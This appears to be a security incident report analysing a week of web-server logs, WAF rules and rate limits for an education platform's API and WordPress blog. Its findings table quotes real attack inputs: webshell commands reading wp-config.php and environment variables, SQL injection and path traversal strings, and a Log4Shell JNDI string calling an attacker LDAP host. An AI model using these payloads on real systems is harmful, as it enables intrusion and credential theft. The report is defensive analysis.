# Part 1 — Cloudflare WAF, Log Analysis, Rate Limiting & Secrets in URLs

## Summary (Read First)

Three urgent findings came out of the 7-day sample (`http-requests.jsonl`, **2,703 requests**, `2026-07-07T00:02:19Z` to `2026-07-13T23:58:58Z`):

1. **Active server compromise (`blog-01`):** A PHP webshell at `/blog/wp-content/uploads/2026/07/cache.php` answered `200 OK` 16 times, returning `id`, `uname -a`, `wp-config.php` (`DB_PASSWORD`), environment variables (`AWS_ACCESS_KEY_ID`, `DB_HOST`), and accepting 3 binary uploads. **WAF rules alone cannot clean a compromised host** — isolate, rebuild, and rotate every secret on `blog-01`.
2. **Broken WAF policy (`Skip WAF for API`):** Rule #2 skipped `http_request_firewall_managed` and `http_request_sbfm` for all `/api/*` traffic, letting 36 SQLi/traversal/Log4Shell probes reach `/api/v1/search` and trigger 18 database error `500`s.
3. **False positives hurting real users:** Rule #4 blocked 85 legitimate Android background media downloads (`okhttp/4.12.0`), and the `30/60s` login rate limit blocked **14 real students** behind a German school NAT IP (`203.0.113.150`).

---

## Task 1 — Attack & Abuse Patterns Found in `http-requests.jsonl`

Query method: Python 3.12 script grouping rows by `(host, path, method, status, securityAction, securityRule, userAgent, responseNote)` and computing unique IPs, ASNs, countries, and peak requests/IP/minute (`per_ip_min = Counter((ip, ts[:16]))`).

| # | Pattern | Evidence (counts, IPs/ASNs, paths, query/note) | Stopped Today? | Severity & Reasoning | Beyond the WAF |
|---|---|---|---|---|---|
| 1 | **WordPress webshell (`cache.php`)** | **16 requests** (13 `GET`, 3 `POST`), `200 OK`, `2026-07-07T01:28Z`–`2026-07-13T18:50Z`. IPs `198.51.100.210` (10), `198.51.100.211` (6), `AS64504` (`RU`). Queries: `c=id`, `c=uname+-a`, `c=cat+../../../wp-config.php`, `c=env`. Responses leaked `DB_PASSWORD`, `AWS_ACCESS_KEY_ID`, `DB_HOST`, and accepted 3 binary uploads. | **No** (`allow`) | **High** — confirmed RCE, credential theft, and file upload on `blog-01`. | Isolate EC2 `wp-blog`, capture forensics/EBS snapshot, rebuild from clean image, rotate DB + AWS keys, disable PHP execution in `uploads/`, patch WP/plugins & PHP 8.1 (EOL Nov 2025). |
| 2 | **SQLi / traversal probes on `/api/v1/search`** | **36 requests** (`GET`), `2026-07-09T00:38Z`–`2026-07-12T20:24Z`. IP `203.0.113.200`, `AS64502` (`DE`). Query: `q=' UNION SELECT email,password_hash FROM users--`, `q=' OR '1'='1`, `q=../../../etc/passwd`. UA: `${jndi:ldap://203.0.113.200:1389/ua}`. **18 × `500`** (`DB error: column count mismatch` ×12, `syntax error at or near "OR"` ×6), 7 × `400`, 11 × `200`. | **No** (`skip` by Rule #2 `Skip WAF for API`) | **High** — DB errors confirm unparameterized SQL and a reachable injection sink. | Fix `/api/v1/search` with parameterized queries, stop returning DB error strings, audit DB/auth logs for successful extraction between 9–12 Jul. |
| 3 | **Distributed credential stuffing on `/api/v1/auth/login`** | **900 `POST` attempts**, `2026-07-10T13:00Z`–`14:06Z`. **60 unique IPs** on `AS64501` (`IN`, `BR`, `TR`, `ID`, `US` — 180 attempts each; 4 takeovers from `TR`, `BR`, `US`, `ID`). UA: `Chrome/109.0`. Max **15 req/IP total, 4 req/min/IP**. **896 × `401`**, **4 × `200` (`login success`)**. | **No** (all `allow`; far below `30/60s` IP limit) | **High** — 4 confirmed account takeovers via low-and-slow distributed stuffing. | Force password resets/session revocation on the 4 accounts, notify users, add per-account lockout/backoff, breached-password checks (HIBP), Turnstile, and MFA/passkeys. |
| 4 | **Voucher enumeration on `/api/v2/vouchers/check`** | **640 `POST` requests**, `2026-07-10T00:13Z`–`2026-07-13T23:58Z`. Single IP `198.51.100.77`, `AS64503` (`SG`). UA: `python-httpx/0.27.0`. **510 × `{"valid": false}`**, **130 × `{"valid": true}`** (20.3% hit rate!). Peak **3 req/min, 14 req/hour**. | **No** (no rate limit rule) | **High** — direct revenue loss: 130 valid vouchers enumerated and exposed. | Rotate/revoke the 130 discovered codes, increase voucher entropy (≥128-bit random), require authentication + per-user attempt limits, add Turnstile & alert on hit-rate spikes. |
| 5 | **WordPress `xmlrpc.php` amplification brute force** | **150 `POST` requests**, `2026-07-08T00:26Z`–`2026-07-13T23:37Z`. IPs `203.0.113.45` (75), `203.0.113.46` (75), `AS64500` (`NL`). `system.multicall` with ~500 `wp.getUsersBlogs` calls each (~75,000 password checks). All `200 OK` (`faultCode 403`). | **No** (Rule #3 `Block xmlrpc` is `enabled = false`) | **Medium** — high password-spray efficiency and CPU load, though no success in sample. | Disable XML-RPC in WordPress/Apache/Nginx config and check with marketing which plugin claimed to need it (usually unnecessary or replaceable). |
| 6 | **WordPress `wp-login.php` `POST` brute force** | **260 `POST` requests**, `2026-07-08T00:27Z`–`2026-07-13T23:32Z`. Same IPs `203.0.113.45/46`, `AS64500` (`NL`). All `200 OK` (`incorrect password`). Meanwhile 12 `GET` requests from the same IPs *were* challenged (`403`, `challenge not solved`). | **No** (Rule #13 only matched `GET`, not `POST`) | **Medium** — direct password-guessing bypass of the existing `wp-login.php` rule. | Move WordPress admin login behind Cloudflare Access (Google Workspace SSO + MFA), enforce strong passwords + login attempt limiting. |
| 7 | **Log4Shell probes in UA & `/blog/` query** | **46 requests** from `203.0.113.200` (`AS64502`, `DE`): 10 on `/blog/` blocked by Managed Ruleset, 36 on `/api/v1/search` skipped by Rule #2. | **Partial** (blog blocked; API skipped) | **Low** — WordPress is PHP and API is non-Java (verify no Java/Log4j downstream log pipelines exist). | Confirm no Java log-ingestion service (e.g., Logstash/Elastic with old Log4j) parses raw `User-Agent` headers. |
| 8 | **Generic scanning (`zgrab`, dotfiles, `wp-config`, `phpinfo`, `/api/v0/`)** | **30 requests** from 20 IPs (`AS396982`, `AS14061`, `AS16509`). UA: `Mozilla/5.0 zgrab/0.x`. All `403` (`Block dotfiles` 16, `Block legacy API v0` 6, `Block wp-config probes` 4, `Block PHP outside WordPress` 4). | **Yes** | **Low** — commodity internet background noise already stopped at the edge. | Keep rules active; ensure origin webservers never serve dotfiles or backup files even if reached directly. |
| 9 | **False positive: Android media downloader blocked** | **85 `GET` requests** to `/api/v1/media/download`, `403` by Rule #4 (`Block scripted clients: okhttp, curl, Go`). 85 unique IPs across DE (43), FR (20), PL (10), IT (6), ES (6). UA: `okhttp/4.12.0`. | **Wrongly blocked** | **Medium (availability)** — breaks offline lesson downloads for Android users until app v6 (~3 months). | Fix Rule #4 to allow `okhttp/4.x` on `/api/v1/media/download`; have app team add `LearnApp/` UA prefix in v6. |
| 10 | **False positive: School NAT hit login rate limit** | **44 `POST` requests** to `/api/v1/auth/login` from `203.0.113.150` (`AS3320`, `DE`) in 55 seconds (`2026-07-09T07:00:00Z`–`07:00:55Z`): **30 × `200`, 14 × `429` (`Login rate limit`)**. All legitimate `LearnApp/5.8–5.9` UAs. | **Wrongly blocked** | **Medium (availability)** — locks classrooms out during 06:00–10:00 UTC. | Raise IP burst ceiling for `/api/v1/auth/` to accommodate school NATs; rely on per-account throttling + Turnstile in app. |

*(All other traffic — `/api/v1/lessons`, `/api/v1/me`, `/api/v1/progress`, `/api/v2/courses`, normal `/api/v1/search?q=algebra+basics`, `/blog/` articles/CSS — was benign `200 allow`.)*

---

## Task 3 — Rate Limiting Gaps (Pro Plan Constraints Respected)

- **Sensitive endpoint with no rate limit:** `POST /api/v2/vouchers/check` (**640 requests, 130 valid codes stolen**, `198.51.100.77`).
- **Abuse allowed:** Unlimited offline-style online oracle returning `{"valid": true|false}` — lets an attacker harvest valid promotional/subscription codes for resale or free access.
- **Why IP rate limiting alone is the *wrong primary tool* here:**
  - On Cloudflare Pro, rate limiting only counts by **IP + `cf.colo.id`** with a max window of **60 seconds**. The attacker ran at **max 3 req/min (14 req/hr)** — even a very tight `5 req/60s` rule would **never trigger**, while `POST /api/v1/auth/` stuffing (`AS64501`, 60 IPs, max 4 req/min/IP) bypassed `30/60s` the same way!
- **What we still put in `zone.tf` (2 of 2 Pro rules):**
  1. **Auth endpoints (`/api/v1/auth/` — covers login, OTP, forgot-password):** Raised from `30` to **`60 req / 60s` per IP+colo** (`block`, `mitigation_timeout = 600`) to stop fast single-IP floods without locking out 40+ student school NATs. Stricter per-account/per-email limits (e.g. 5 failed logins or 3 OTP resends per 15 min) **must** live in the app.
  2. **Voucher check (`/api/v2/vouchers/check`):** Added **`10 req / 60s` per IP+colo** (`block`, `mitigation_timeout = 600`) to stop high-rate burst scraping immediately (plus a temporary tactical `python-httpx/` UA block — trivially spoofable, not a durable control). Real fix lives in the API: high-entropy codes, authentication, per-account rate limits, and Turnstile.

*(Note: Cloudflare Pro rate-limit expressions cannot filter on `method`, `ip.src`, or `user_agent` — verified in `zone.tf`. Also added a temporary `AS64501` ASN block with a `2026-08-10` review date to contain distributed stuffing immediately until app-layer protections ship.)*

---

## Task 4 — Secrets in URLs (`GET /api/v1/media/download?access_token=...`) — 5 Lines

1. **207 requests** carry HS256 JWTs (`access_token`) in the query string — HTTPS encrypts them from **ISPs/routers on the wire**, **not** after TLS termination.
2. Query strings are logged in plaintext by **Cloudflare edge logs, ALB/Ingress logs, TLS-inspecting proxies, CDN caches, browser history, and `Referer` headers** — any reader can replay them before expiry.
3. Also keep JWT payloads free of sensitive PII (JWT payloads are only base64url-encoded, not encrypted).
4. **App fix:** Send the JWT in an **`Authorization: Bearer <token>` header** (preferred over `POST` for `GET` downloads/caching/range requests) or mint short-lived (≤60s) resource-scoped pre-signed URLs.
5. **Edge fix:** Strip/redact `access_token` in edge and origin log pipelines immediately, and reject query-string tokens at the edge once mobile v6 migrates.
